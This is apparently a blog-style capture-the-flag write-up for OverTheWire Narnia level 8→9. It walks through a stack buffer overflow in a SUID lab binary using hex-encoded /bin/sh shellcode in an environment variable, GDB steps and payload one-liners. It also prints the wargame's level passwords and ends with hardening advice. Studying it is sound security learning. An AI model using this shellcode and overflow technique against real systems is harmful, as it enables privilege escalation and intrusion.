---
title: "OverTheWire Narnia — Level 8 → 9 Walkthrough"
description: "Step-by-step solution for OverTheWire Narnia Level 8 → 9."
pubDate: "2024-07-09"
slug: "overTheWire-Narnia-Level-8-to-9"
category: "Pwn"
series: "narnia"
seriesOrder: 9
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "shellcode", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia9.html"
comments: true
readingTime: 6
---

## Login

```bash
ssh narnia8@narnia.labs.overthewire.org -p 2226
# password: mohthuphog
```

---

## Task

Binary: **`/narnia/narnia8`**

```bash
cd /narnia
./narnia8
# ./narnia8 argument
./narnia8 test
# prints: test
```

The binary just prints back whatever we pass in.

---

## Source Code

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int i;

void func(char *b){
    char *blah = b;
    char bok[20];

    memset(bok, '\0', sizeof(bok));
    for(i=0; blah[i] != '\0'; i++)
        bok[i]=blah[i];

    printf("%s\n", bok);
}

int main(int argc, char **argv){
    if(argc > 1) func(argv[1]);
    else printf("%s argument\n", argv[0]);
    return 0;
}
```

### Analysis

* `bok` is only 20 bytes, but the `for` loop copies until it encounters a null byte (`'\0'`) with **no bounds check** → classic unbounded stack buffer overflow.
* Because `bok` is zeroed first by `memset` and then filled with 20+ non-null bytes, `printf("%s\n", bok)` keeps reading past `bok[19]` into adjacent stack words until it hits a `0x00` byte—leaking a live stack pointer right on `stdout`.
* Notice that `int i;` is declared **globally** (in `.bss`), not as a local variable inside `func`. Overflowing `bok` won't corrupt the loop counter `i`; instead, it immediately overwrites the local pointer `char *blah` that sits between `bok` and the saved frame pointer (`ebp`).

* A 20-byte buffer is too small for our 35-byte `/bin/sh` shellcode payload, so we stage the shellcode in an environment variable (**ret2env**) and redirect `eip` there.

---

## Under the Hood: Stack Layout & Pointer Drift

To see why `narnia8` behaves differently from a standard `strcpy` overflow, look at how GCC lays out `func(char *b)` under the 32-bit x86 `cdecl` ABI:

```text
  Lower addresses (stack top, $esp)
  +------------------------------+
  | bok[0 .. 19]     (20 bytes)  | <-- filled by loop (no '\0' if len >= 20)
  +------------------------------+
  | char *blah       (4 bytes)   | <-- overwritten at i = 20..23!
  +------------------------------+
  | Saved EBP        (4 bytes)   | <-- overwritten with "AAAA"
  +------------------------------+
  | Saved EIP (ret)  (4 bytes)   | <-- overwritten with SHELLCODE address
  +------------------------------+
  | Arg: char *b     (4 bytes)   |
  +------------------------------+
  Higher addresses (toward argv / envp)

  Global segment (.bss): [ int i ]   <-- safe from stack overflow
```

Two kernel and compiler details drive every step of this exploit:

1. **Mid-copy pointer hijacking (`blah`):** On every iteration, the CPU reads `blah[i]` and writes to `bok[i]`. Once `i` hits `20`, `bok[20..23]` lands directly on `blah`. If those four bytes become junk like `0x41414141`, iteration `i = 21` dereferences an unmapped address and crashes with `SIGSEGV` before ever touching saved `eip`. To keep the loop alive through saved `ebp` and saved `eip`, bytes 20–23 must overwrite `blah` with a valid stack pointer back into our input string so `blah[24..31]` still reads `"AAAA"` + the target return address + `'\0'`.
2. **Why `argv` length shifts stack addresses:** When the Linux kernel executes a binary via `execve`, it copies `argv` and `envp` strings onto the top of the user stack before transferring control to the ELF entry point. Extending `argv[1]` by 1 byte pushes its start address downward by roughly 1 byte (modulo stack alignment), which is why our forged `blah` pointer has to decrement alongside the input length.
3. **SUID VFS context & disabled mitigations:** `/narnia/narnia8` has the SUID bit set and is owned by `narnia9`, so the VFS sets `euid=narnia9` at `execve` time. The binary is compiled as a 32-bit non-PIE ELF (`0x080484a7` in `.text`) with no stack canary and an executable stack (`NX` disabled), allowing the CPU to jump straight into shellcode sitting on the environment stack.

---

## Exploitation Walkthrough

### Step 1: Inspect the stack in GDB

Set a breakpoint at the `printf` call inside `func`:

```gdb
gdb /narnia/narnia8
(gdb) disas func
(gdb) break *func+106
```

Run with 20 `A`s:

```gdb
(gdb) run $(python -c 'print 20*"A"')
(gdb) x/16wx $esp
```

We observe:

* Addresses of our input appear (e.g. `0xffffd871`)
* Return address of `main` (e.g. `0x080484a7`).

As we increase input length to 21, 22, … one byte of the saved address is corrupted. Each added byte requires us to **decrement the pointer address by 1** to stay aligned—keeping `blah` pointed inside our `argv[1]` buffer so the loop finishes copying the remaining bytes cleanly until the trailing `'\0'`.

---

### Step 2: Control EIP

Payload pattern:

```
"A"*20 + <adjusted pointer> + "AAAA" + "CCCC"
```

Once tuned, EIP becomes `0x43434343` (CCCC), proving control.

---

### Step 3: Place shellcode in environment

Because `execve` places environment strings high on the stack—above `main`'s stack frame and undisturbed by `func`'s local overflow—an environment variable gives us plenty of room for our 35-byte `/bin/sh` shellcode:

```bash
export SHELLCODE=$(printf \
"\x31\xc0\x31\xdb\x31\xc9\x99\xb0\xa4\xcd\x80"\
"\x6a\x0b\x58\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e"\
"\x89\xe3\x51\x89\xe2\x53\x89\xe1\xcd\x80")
```

In GDB, locate it:

```gdb
(gdb) x/s *((char **)environ)
# ... eventually shows "SHELLCODE=..."
# example at 0xffffde92
```

Replace “CCCC” in payload with this address (little-endian):

```gdb
(gdb) run $(python -c 'print 20*"A" + "\x40\xd8\xff\xff" + "AAAA" + "\x92\xde\xff\xff"')
# → /bin/dash
```

---

### Step 4: Outside GDB

GDB alters the stack layout because it injects debugger environment variables (`LINES`, `COLUMNS`), modifies `_`, and launches the binary with a canonical path. To locate `SHELLCODE` in a real shell environment, compile a small helper:

```c
// /tmp/find_addr.c
#include <stdio.h>
#include <stdlib.h>
int main(int argc, char* argv[]){
    printf("%s is at %p\n", argv[1], getenv(argv[1]));
}
```

```bash
cd /tmp
gcc -m32 find_addr.c -o find_addr
./find_addr SHELLCODE
# e.g. SHELLCODE is at 0xffffdea1
```

Note that `argv[0]` length also affects stack offsets: `./find_addr` (11 chars) differs slightly from `/narnia/narnia8` (15 chars), so invoking both binaries with equal-length `argv[0]` paths (or adding a short `\x90` NOP sled before the shellcode) makes the target address much more forgiving.

Find adjusted input pointer from program output (subtract \~12), then build payload:

```bash
/narnia/narnia8 $(python -c 'print 20*"A" + "\x5e\xd8\xff\xff" + "AAAA" + "\xa1\xde\xff\xff"')
```

And boom:

```bash
$ whoami
narnia9
$ cat /etc/narnia_pass/narnia9
eiL5fealae
```

---

## Password

```
eiL5fealae
```

---

## Companion Inspection & Debugging Notes

Before launching GDB, quick static checks confirm why this setup is viable:

* **`readelf -l /narnia/narnia8`** — inspect the `GNU_STACK` program header; an `RWE` flag confirms the stack is mapped executable (no NX).
* **`objdump -d -M intel /narnia/narnia8`** — verify the exact stack frame offsets of `bok` and `blah` relative to `ebp` inside `func` instead of guessing padding.
* **Watch for `0x00` bytes** — because the copy loop terminates on `'\0'`, any address containing a null byte truncates the payload prematurely. Checking `printf` output or shifting the payload/environment variable by a few bytes avoids `0x00` in the target bytes.

---

## Key Takeaways

* Unbounded character loops are just as dangerous as `strcpy`, and global loop indices (`int i`) won't stop an adjacent local pointer (`char *blah`) from being hijacked mid-copy.
* Leaving a 20-byte buffer un-terminated lets `printf("%s", bok)` leak neighboring stack addresses, and each extra byte in `argv[1]` shifts stack addresses downward.
* Environment variables (`environ`) sit reliably above local stack frames for ret2env when the buffer is too small.
* Always test addresses **outside GDB**.

---

## Hardening Note: Blocking Stack & Environment Execution

On modern Linux systems, four independent layers shut down every step of this exploit:

1. **Bounded copying in C:** Replacing the raw `for` loop with `snprintf(bok, sizeof(bok), "%s", b)` or checking `i < sizeof(bok) - 1` guarantees `bok` stays within its 20-byte allocation and always retains a trailing `'\0'`.
2. **Stack Canaries (`-fstack-protector-strong`):** GCC places a random canary word between local buffers and saved `ebp`/`eip`. Overwriting saved `eip` triggers `__stack_chk_fail` and aborts before `ret`.
3. **NX / `W^X` (`GNU_STACK` `RW`):** Modern toolchains mark the stack non-executable, so jumping to `SHELLCODE` in `environ` raises an immediate `SIGSEGV` instead of executing instructions.
4. **ASLR + PIE (`-fPIE -pie`):** Kernel ASLR randomizes the stack and `environ` base on every `execve`, breaking hardcoded stack pointers and `getenv()` guesses from a separate helper process.

---

## Thanks for reading!

You’ve now cleared **all Narnia levels (0 → 9)** 🎉. Time to celebrate and move on to the next wargame!

![Congrats](/assets/images/advice/cinema.gif)

